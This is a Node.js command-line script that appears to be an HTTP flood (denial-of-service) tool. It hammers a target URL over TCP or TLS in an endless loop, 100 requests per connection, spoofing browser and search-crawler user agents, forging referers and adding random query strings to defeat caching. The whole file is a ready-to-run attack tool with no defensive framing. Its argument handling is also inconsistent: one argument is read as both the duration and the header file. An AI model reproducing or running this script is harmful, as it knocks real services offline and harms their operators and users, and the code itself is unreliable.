const net = require('net');
const tls = require('tls');
const fs = require('fs');
const url = require('url');

// Global variables
let host = "";
let port = "80";
let page = "";
let mode = "";
const abcd = "asdfghjklqwertyuiopzxcvbnmASDFGHJKLQWERTYUIOPZXCVBNM";
const start = { started: false };

const acceptall = [
    "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\nAccept-Language: en-US,en;q=0.5\r\nAccept-Encoding: gzip, deflate\r\n",
    "Accept-Encoding: gzip, deflate\r\n",
    "Accept-Language: en-US,en;q=0.5\r\nAccept-Encoding: gzip, deflate\r\n",
    "Accept: text/html, application/xhtml+xml, application/xml;q=0.9, */*;q=0.8\r\nAccept-Language: en-US,en;q=0.5\r\nAccept-Charset: iso-8859-1\r\nAccept-Encoding: gzip\r\n",
    "Accept: application/xml,application/xhtml+xml,text/html;q=0.9, text/plain;q=0.8,image/png,*/*;q=0.5\r\nAccept-Charset: iso-8859-1\r\n",
    "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\nAccept-Encoding: br;q=1.0, gzip;q=0.8, *;q=0.1\r\nAccept-Language: utf-8, iso-8859-1;q=0.5, *;q=0.1\r\nAccept-Charset: utf-8, iso-8859-1;q=0.5\r\n",
    "Accept: image/jpeg, application/x-ms-application, image/gif, application/xaml+xml, image/pjpeg, application/x-ms-xbap, application/x-shockwave-flash, application/msword, */*\r\nAccept-Language: en-US,en;q=0.5\r\n",
    "Accept: text/html, application/xhtml+xml, image/jxr, */*\r\nAccept-Encoding: gzip\r\nAccept-Charset: utf-8, iso-8859-1;q=0.5\r\nAccept-Language: utf-8, iso-8859-1;q=0.5, *;q=0.1\r\n",
    "Accept: text/html, application/xml;q=0.9, application/xhtml+xml, image/png, image/webp, image/jpeg, image/gif, image/x-xbitmap, */*;q=0.1\r\nAccept-Encoding: gzip\r\nAccept-Language: en-US,en;q=0.5\r\nAccept-Charset: utf-8, iso-8859-1;q=0.5\r\n",
    "Accept: text/html, application/xhtml+xml, application/xml;q=0.9, */*;q=0.8\r\nAccept-Language: en-US,en;q=0.5\r\n",
    "Accept-Charset: utf-8, iso-8859-1;q=0.5\r\nAccept-Language: utf-8, iso-8859-1;q=0.5, *;q=0.1\r\n",
    "Accept: text/html, application/xhtml+xml",
    "Accept-Language: en-US,en;q=0.5\r\n",
    "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\nAccept-Encoding: br;q=1.0, gzip;q=0.8, *;q=0.1\r\n",
    "Accept: text/plain;q=0.8,image/png,*/*;q=0.5\r\nAccept-Charset: iso-8859-1\r\n"
];

let key = "";
const choice = ["Macintosh", "Windows", "X11"];
const choice2 = ["68K", "PPC", "Intel Mac OS X"];
const choice3 = ["Win3.11", "WinNT3.51", "WinNT4.0", "Windows NT 5.0", "Windows NT 5.1", "Windows NT 5.2", "Windows NT 6.0", "Windows NT 6.1", "Windows NT 6.2", "Win 9x 4.90", "WindowsCE", "Windows XP", "Windows 7", "Windows 8", "Windows NT 10.0; Win64; x64"];
const choice4 = ["Linux i686", "Linux x86_64"];
const choice5 = ["chrome", "spider", "ie"];
const choice6 = [".NET CLR", "SV1", "Tablet PC", "Win64; IA64", "Win64; x64", "WOW64"];
const spider = [
    "AdsBot-Google ( http://www.google.com/adsbot.html)",
    "Baiduspider ( http://www.baidu.com/search/spider.htm)",
    "FeedFetcher-Google; ( http://www.google.com/feedfetcher.html)",
    "Googlebot/2.1 ( http://www.googlebot.com/bot.html)",
    "Googlebot-Image/1.0",
    "Googlebot-News",
    "Googlebot-Video/1.0",
];
const referers = [
    "https://www.google.com/search?q=",
    "https://check-host.net/",
    "https://www.facebook.com/",
    "https://www.youtube.com/",
    "https://www.fbi.com/",
    "https://www.bing.com/search?q=",
    "https://r.search.yahoo.com/",
    "https://www.cia.gov/index.html",
    "https://vk.com/profile.php?auto=",
    "https://www.usatoday.com/search/results?q=",
    "https://help.baidu.com/searchResult?keywords=",
    "https://steamcommunity.com/market/search?q=",
    "https://www.ted.com/search?q=",
    "https://play.google.com/store/search?q=",
];

function getRandomInt(min, max) {
    return Math.floor(Math.random() * (max - min + 1)) + min;
}

function getuseragent() {
    const platform = choice[getRandomInt(0, choice.length - 1)];
    let os;
    
    if (platform === "Macintosh") {
        os = choice2[getRandomInt(0, choice2.length - 1)];
    } else if (platform === "Windows") {
        os = choice3[getRandomInt(0, choice3.length - 1)];
    } else if (platform === "X11") {
        os = choice4[getRandomInt(0, choice4.length - 1)];
    }
    
    const browser = choice5[getRandomInt(0, choice5.length - 1)];
    
    if (browser === "chrome") {
        const webkit = getRandomInt(500, 599);
        const uwu = getRandomInt(10, 99) + ".0" + getRandomInt(1000, 9999) + "." + getRandomInt(0, 999);
        return "Mozilla/5.0 (" + os + ") AppleWebKit/" + webkit + ".0 (KHTML, like Gecko) Chrome/" + uwu + " Safari/" + webkit;
    } else if (browser === "ie") {
        const uwu = getRandomInt(10, 99) + ".0";
        const engine = getRandomInt(10, 99) + ".0";
        const option = getRandomInt(0, 1);
        let token = "";
        
        if (option === 1) {
            token = choice6[getRandomInt(0, choice6.length - 1)] + "; ";
        }
        
        return "Mozilla/5.0 (compatible; MSIE " + uwu + "; " + os + "; " + token + "Trident/" + engine + ")";
    }
    
    return spider[getRandomInt(0, spider.length - 1)];
}

function contain(char, x) {
    return char.includes(x) ? 1 : 0;
}

function readHeaderFile(filename) {
    try {
        const data = fs.readFileSync(filename, 'utf8');
        return data.split('\n').map(line => line.trim()).join('\r\n');
    } catch (err) {
        console.error(`Error reading header file: ${err}`);
        return "";
    }
}

async function flood() {
    const addr = host + ":" + port;
    let header = "";
    
    if (mode === "get") {
        header += " HTTP/1.1\r\nHost: " + addr + "\r\n";
        
        if (process.argv[5] === "nil") {
            header += "Connection: Keep-Alive\r\nCache-Control: max-age=0\r\n";
            header += "User-Agent: " + getuseragent() + "\r\n";
            header += acceptall[getRandomInt(0, acceptall.length - 1)];
            header += "Referer: " + referers[getRandomInt(0, referers.length - 1)] + "\r\n";
        } else {
            header += readHeaderFile(process.argv[5]);
        }
    } else if (mode === "post") {
        let data = "";
        
        if (process.argv[5] !== "nil") {
            header += readHeaderFile(process.argv[5]);
        } else {
            data = "f";
        }
        
        header += "POST " + page + " HTTP/1.1\r\nHost: " + addr + "\r\n";
        header += "Connection: Keep-Alive\r\nContent-Type: x-www-form-urlencoded\r\nContent-Length: " + data.length + "\r\n";
        header += "Accept-Encoding: gzip, deflate\r\n\n" + data + "\r\n";
    }
    
    // Wait for start signal
    while (!start.started) {
        await new Promise(resolve => setTimeout(resolve, 10));
    }
    
    while (true) {
        let socket;
        
        try {
            if (port === "443") {
                socket = tls.connect({
                    host: host,
                    port: port,
                    rejectUnauthorized: false,
                    servername: host
                });
            } else {
                socket = net.connect(port, host);
            }
            
            socket.on('error', (err) => {
                // Connection errors are expected in flood scenarios
            });
            
            socket.on('connect', () => {
                for (let i = 0; i < 100; i++) {
                    let request = "";
                    
                    if (mode === "get") {
                        request += "GET " + page + key;
                        request += getRandomInt(0, 2147483647) + 
                                  abcd[getRandomInt(0, abcd.length - 1)] + 
                                  abcd[getRandomInt(0, abcd.length - 1)] + 
                                  abcd[getRandomInt(0, abcd.length - 1)] + 
                                  abcd[getRandomInt(0, abcd.length - 1)];
                    }
                    
                    request += header + "\r\n";
                    socket.write(request);
                }
                socket.end();
            });
            
        } catch (err) {
            console.log("Connection timed out");
        }
    }
}

function main() {
    console.log("\x1b[35m\t\t╔═╗╔╦╗╔╦╗╔═╗╔═╗╦╔═  ╔═╗╔═╗╔╗╔╔╦╗         ");
    console.log("\x1b[35m\t\t╠═╣ ║  ║ ╠═╣║  ╠╩╗  ╚═╗║╣ ║║║ ║║         ");
    console.log("\x1b[35m\t\t╩ ╩ ╩  ╩ ╩ ╩╚═╝╩ ╩  ╚═╝╚═╝╝╚╝═╩╝          ");
    
    if (process.argv.length !== 6) {
        console.log("Post Mode will use header.txt as data");
        console.log("If you are using linux please run 'ulimit -n 999999' first!!!");
        console.log("Usage: ", process.argv[1], "<url> <threads> <get/post> <seconds> <header.txt/nil>");
        process.exit(1);
    }
    
    const targetUrl = process.argv[2];
    let parsedUrl;
    
    try {
        parsedUrl = new URL(targetUrl);
    } catch (err) {
        console.log("Please input a correct url");
        process.exit(1);
    }
    
    host = parsedUrl.hostname;
    
    if (parsedUrl.protocol === "https:") {
        port = "443";
    } else {
        port = parsedUrl.port || "80";
    }
    
    page = parsedUrl.pathname;
    
    if (process.argv[4] !== "get" && process.argv[4] !== "post") {
        console.log('Wrong mode, Only can use "get" or "post"');
        return;
    }
    
    mode = process.argv[4];
    
    const threads = parseInt(process.argv[3]);
    const limit = parseInt(process.argv[5]);
    
    if (isNaN(threads)) {
        console.log("Threads should be an integer");
        process.exit(1);
    }
    
    if (isNaN(limit)) {
        console.log("Limit should be an integer");
        process.exit(1);
    }
    
    if (contain(page, "?") === 0) {
        key = "?";
    } else {
        key = "&";
    }
    
    // Start flood threads
    const promises = [];
    for (let i = 0; i < threads; i++) {
        promises.push(flood());
        process.stdout.write(`\rStart Threads [${i + 1}] are ready [${i + 1}]`);
    }
    
    console.log("\nFlood will end in " + process.argv[5] + " seconds.");
    
    // Start the flood
    start.started = true;
    
    // Stop after specified time
    setTimeout(() => {
        console.log("Flood completed.");
        process.exit(0);
    }, limit * 1000);
}

// Run the main function
if (require.main === module) {
    main();
}

module.exports = {
    getuseragent,
    flood,
    main
};